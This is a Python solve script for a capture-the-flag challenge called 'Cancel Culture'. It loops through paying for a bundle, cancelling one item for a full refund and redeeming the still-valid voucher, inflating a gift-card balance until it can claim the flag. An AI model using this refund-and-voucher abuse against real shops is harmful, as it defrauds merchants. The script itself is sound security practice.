"""Cancel Culture solve: pay bundle -> cancel CASE-01 (full refund, voucher stays valid) -> redeem voucher. +$100/cycle."""
import json, sys, time, uuid, urllib.request

B = "https://cancelculture.ctf.schlisa.org"
S = sys.argv[1] if len(sys.argv) > 1 else str(uuid.uuid4())

def r(method, path, body=None):
    time.sleep(0.4)
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(B + path, data=data, method=method,
                                 headers={"X-Session": S, "Content-Type": "application/json"})
    with urllib.request.urlopen(req, timeout=15) as resp:
        return json.loads(resp.read())

bal = r("GET", "/balance")["gift_card"]
print("session", S, "start", bal)
while bal < 10000:
    p = r("POST", "/pay", {"sku": "BUNDLE-01"})
    c = r("POST", "/cancel-item", {"order": p["order"], "sku": "CASE-01"})
    v = r("POST", "/redeem", {"code": p["voucher"]})
    bal = v["gift_card"]
    print(p["order"], c.get("refunded"), bal, flush=True)
print(json.dumps(r("POST", "/flag")))
